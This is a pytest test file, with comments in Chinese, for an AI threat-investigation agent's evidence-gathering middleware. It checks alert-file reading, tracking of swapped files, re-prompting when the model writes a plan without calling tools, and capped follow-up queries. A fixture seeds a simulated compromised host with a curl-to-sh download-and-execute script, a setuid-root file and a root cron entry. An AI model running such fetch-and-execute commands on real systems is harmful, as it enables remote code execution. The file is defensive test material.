"""取证阶段的三道保障：先看告警文件内容、只写计划不查会被提醒、复核缺什么只补查一轮。"""

from __future__ import annotations

from datetime import datetime, timezone

from langchain_core.messages import AIMessage
import pytest

from middleware_harness import RUN, TENANT, RecordingModel, scripted_model, scripted_runner, seed_store
from threat_agent.case_management.application.intake import initialize_state
from threat_agent.contracts import DatasetManifest, ToolRuntimeContext
from threat_agent.data_foundation.adapters.unified_investigation_data import SQLiteUnifiedInvestigationDataAdapter
from threat_agent.data_foundation import (
    BatchIngestionService, ReferenceEventParser, SituationalAwarenessDataAdapter,
)

SCRIPT = "#!/bin/bash\ncurl http://203.0.113.9/x | sh\n"


@pytest.fixture
def data(tmp_path):
    store = seed_store(tmp_path)
    parser = ReferenceEventParser()

    def scan(event_id, kind, path, **fields):
        return {"event_id": event_id, "event_type": kind, "domain": "file", "source_system": "file-scan",
                "observed_at": "2026-04-23T03:30:00Z", "host_id": "host-1",
                "subject_refs": [f"file:host-1:{path}"], "data": {"path": path, **fields}}

    BatchIngestionService(store, parser).ingest_payloads(DatasetManifest(
        tenant_id=TENANT, dataset_id="scan", dataset_version="1", batch_id="scan", source_system="file-scan",
        connector_version="1", parser_name=parser.name, parser_version=parser.version,
    ), [scan("c1", "file_content", "/tmp/a", content=SCRIPT),
        scan("s1", "file_stat_snapshot", "/tmp/a", mode="4755", owner="root"),
        scan("c2", "file_content", "/etc/cron.d/b", content="* * * * * root /tmp/b")],
        ingested_at=datetime(2026, 8, 12, tzinfo=timezone.utc))
    yield SituationalAwarenessDataAdapter(SQLiteUnifiedInvestigationDataAdapter(store))
    store.close()


@pytest.fixture
def state():
    return initialize_state({"File_path": "/tmp/a", "File_hash": "h", "source": "host-1", "Detail": "{}"})


def _paths(result):
    return {item.extension["source_data"]["path"] for item in result.activities}


def test_file_contents_are_found_by_path_and_the_scope_says_so(data, state):
    runner = scripted_runner(state, data=data)
    context = ToolRuntimeContext(tenant_id=TENANT, case_id=state.case_id, run_id=RUN, scope=state.scope)
    ask = lambda **arguments: runner.gateway.invoke("query_file_contents", arguments, context, state.tool_ledger)
    found = ask(host_refs=["host-1"], paths=["/tmp/a"])
    assert len(found.activities) == found.execution_boundary.returned_count == 2 and _paths(found) == {"/tmp/a"}
    assert {item.activity_ref for item in found.evidence_references} == {item.activity_id for item in found.activities}
    assert found.execution_boundary.applied_scope.filters["paths"] == ["/tmp/a"]
    assert _paths(ask(host_refs=["host-1"])) == {"/tmp/a", "/etc/cron.d/b"}
    assert ask(host_refs=["host-1"], paths=["/没有"]).activities == []


def test_alert_file_content_is_read_before_the_model_starts(data, state):
    model = scripted_model()
    result = scripted_runner(state, data=data, model=model, read_alert_file=True).run(state)
    assert [trace.tool_name for trace in result.tool_ledger.traces][0] == "query_file_contents"
    first = model.seen[0][-1].content
    assert "203.0.113.9" in first and "4755" in first
    assert len(model.seen) == 1


@pytest.fixture
def swapped(tmp_path):
    """文件先按变更单装好，五小时后被另一个文件换掉。"""

    store = seed_store(tmp_path)
    parser = ReferenceEventParser()
    path = "/usr/local/sbin/hotfix"

    def event(event_id, kind, domain, when, refs, **data):
        return {"event_id": event_id, "event_type": kind, "domain": domain, "source_system": "audit",
                "observed_at": when, "host_id": "host-1", "subject_refs": refs, "data": data}

    def change(event_id, operation, when, sha):
        return event(event_id, "file_event", "file", when, ["host:host-1", f"file:host-1:{sha}"],
                     path=path, operation=operation, content_sha256=sha)

    def login(event_id, when, source_ip):
        return event(event_id, "login_event", "authentication", when, ["host:host-1", "user:eng"],
                     user="eng", source_ip=source_ip, result="success", service="sshd")

    BatchIngestionService(store, parser).ingest_payloads(DatasetManifest(
        tenant_id=TENANT, dataset_id="swap", dataset_version="1", batch_id="swap", source_system="audit",
        connector_version="1", parser_name=parser.name, parser_version=parser.version,
    ), [change("w1", "create", "2026-04-23T03:00:00Z", "a" * 64), change("w2", "write", "2026-04-23T08:03:00Z", "b" * 64),
        login("l1", "2026-04-23T02:55:00Z", "10.0.0.5"), login("l2", "2026-04-23T08:00:00Z", "198.51.100.7"),
        login("l3", "2026-04-23T05:30:00Z", "10.0.0.99"),
        event("r1", "operations_record", "operations", "2026-04-22T03:00:00Z", ["host:host-1"], text="交付文件 hotfix"),
        event("r2", "operations_record", "operations", "2026-04-22T03:00:00Z", ["host:host-1"], text="无关的巡检")],
        ingested_at=datetime(2026, 8, 12, tzinfo=timezone.utc))
    yield SituationalAwarenessDataAdapter(SQLiteUnifiedInvestigationDataAdapter(store))
    store.close()


def test_opening_follows_the_path_even_after_the_file_was_swapped(swapped):
    state = initialize_state({"File_path": "/usr/local/sbin/hotfix", "File_hash": "b" * 64, "source": "host-1", "Detail": "{}"})
    model = scripted_model()
    result = scripted_runner(state, data=swapped, model=model, read_alert_file=True).run(state)
    first = model.seen[0][-1].content
    assert "先后有 2 个内容不同的文件" in first and "2026-04-23T08:03:00" in first
    assert "10.0.0.5" in first and "198.51.100.7" in first
    assert "10.0.0.99" not in first, "离改动很远的登录不塞给模型"
    assert "交付文件 hotfix" in first and "无关的巡检" not in first
    assert len(result.tool_ledger.traces) == 5 and len(model.seen) == 1


def test_login_windows_merge_neighbours_and_stay_few():
    from datetime import timedelta
    from threat_agent.bootstrap.middleware_runtime import _login_windows

    start = datetime(2026, 1, 1, tzinfo=timezone.utc)
    assert len(_login_windows([start, start + timedelta(minutes=20)])) == 1
    many = _login_windows([start + timedelta(days=day) for day in range(9)])
    assert len(many) == 3 and many[0][0] < start and many[-1][1] > start + timedelta(days=8)


def test_plan_written_as_text_is_sent_back_once_to_be_carried_out(data, state):
    call = AIMessage(content="", tool_calls=[
        {"name": "query_process_activities", "args": {"host_refs": ["host-1"]}, "id": "c", "type": "tool_call"}])
    events = []
    model = RecordingModel(messages=iter([
        AIMessage(content="下一步用 query_process_activities 查是谁启动的"), call, AIMessage(content="查完了")]))
    result = scripted_runner(state, data=data, model=model, emit=lambda *event: events.append(event)).run(state)
    assert [trace.tool_name for trace in result.tool_ledger.traces] == ["query_process_activities"]
    assert "没有实际调用" in model.seen[1][-1].content
    assert sum("只写了查询计划" in event[1] for event in events) == 1


def test_follow_up_is_one_model_call_with_at_most_three_queries(data, state):
    calls = [{"name": "query_file_contents", "args": {"paths": [f"/f{index}"]}, "id": f"c{index}", "type": "tool_call"}
             for index in range(5)]
    model = RecordingModel(messages=iter([AIMessage(content="done"), AIMessage(content="", tool_calls=calls)]))
    events = []
    runner = scripted_runner(state, data=data, model=model, emit=lambda *event: events.append(event))
    result = runner.run(state)
    assert runner._follow_up(result, "脚本里写了什么") == 3
    assert len(model.seen) == 2 and "脚本里写了什么" in model.seen[1][-1].content
    assert result.budget.tool_calls_used == 3 and len(result.tool_ledger.traces) == 3
    assert [event for event in events if event[0] == "round"]


def test_follow_up_failure_leaves_the_existing_records_in_charge(data, state):
    class Broken(RecordingModel):
        def _generate(self, messages, **kwargs):
            if len(self.seen) >= 1:
                raise RuntimeError("服务断了")
            return super()._generate(messages, **kwargs)

    runner = scripted_runner(state, data=data, model=Broken(messages=iter([AIMessage(content="done")])))
    assert runner._follow_up(runner.run(state), "内容") == 0


def test_older_data_adapters_that_ignore_the_path_filter_are_still_filtered(swapped, monkeypatch):
    original = type(swapped).query_file
    monkeypatch.setattr(type(swapped), "query_file", lambda self, query: original(self, query.model_copy(update={"paths": []})))
    state = initialize_state({"File_path": "/x", "File_hash": "h", "source": "host-1", "Detail": "{}"})
    runner = scripted_runner(state, data=swapped)
    context = ToolRuntimeContext(tenant_id=TENANT, case_id=state.case_id, run_id=RUN, scope=state.scope)
    ask = lambda path: runner.gateway.invoke(
        "query_file_activities", {"host_refs": ["host-1"], "paths": [path]}, context, state.tool_ledger)
    assert len(ask("/usr/local/sbin/hotfix").activities) == 2
    other = ask("/没有")
    assert other.activities == [] and other.execution_boundary.returned_count == 0
